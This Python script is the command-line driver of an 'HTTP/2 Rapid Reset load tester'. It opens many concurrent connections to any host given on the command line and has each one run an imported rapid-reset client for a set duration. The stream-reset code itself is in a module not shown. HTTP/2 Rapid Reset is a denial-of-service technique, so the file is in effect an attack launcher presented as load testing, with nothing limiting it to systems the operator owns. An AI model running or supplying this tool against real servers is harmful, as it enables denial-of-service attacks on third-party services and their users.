import argparse
import asyncio
import sys

import uvloop

from utils.h2_client import H2RapidResetClient
from utils.metrics import Metrics

uvloop.install()


async def worker(host, port, scheme, streams, duration, metrics, verify_tls, path):
    try:
        client = H2RapidResetClient(host, port, scheme, verify_tls, path)
        metrics.inc_connections()
        await client.run(streams_per_conn=streams, duration=duration)
        metrics.inc_requests(streams)
    except Exception:
        metrics.inc_errors()


async def main(args):
    metrics = Metrics()
    tasks = [
        asyncio.create_task(
            worker(
                args.host, args.port, args.scheme, args.streams,
                args.duration, metrics, args.insecure, args.path,
            )
        )
        for _ in range(args.connections)
    ]
    await asyncio.gather(*tasks)
    print(metrics.report())


def parse_args():
    p = argparse.ArgumentParser(description="HTTP/2 Rapid Reset load tester")
    p.add_argument("--host", required=True)
    p.add_argument("--port", type=int, default=443)
    p.add_argument("--scheme", default="https", choices=["http", "https"])
    p.add_argument(
        "--path",
        default="/",
        help="Path hoặc danh sách path phân tách bằng dấu phẩy, ví dụ: /catalog,/api/v1",
    )
    p.add_argument("--connections", type=int, default=10)
    p.add_argument("--streams", type=int, default=100)
    p.add_argument("--duration", type=int, default=60)
    p.add_argument("--insecure", action="store_true")
    return p.parse_args()


if __name__ == "__main__":
    try:
        asyncio.run(main(parse_args()))
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user", file=sys.stderr)
        sys.exit(130)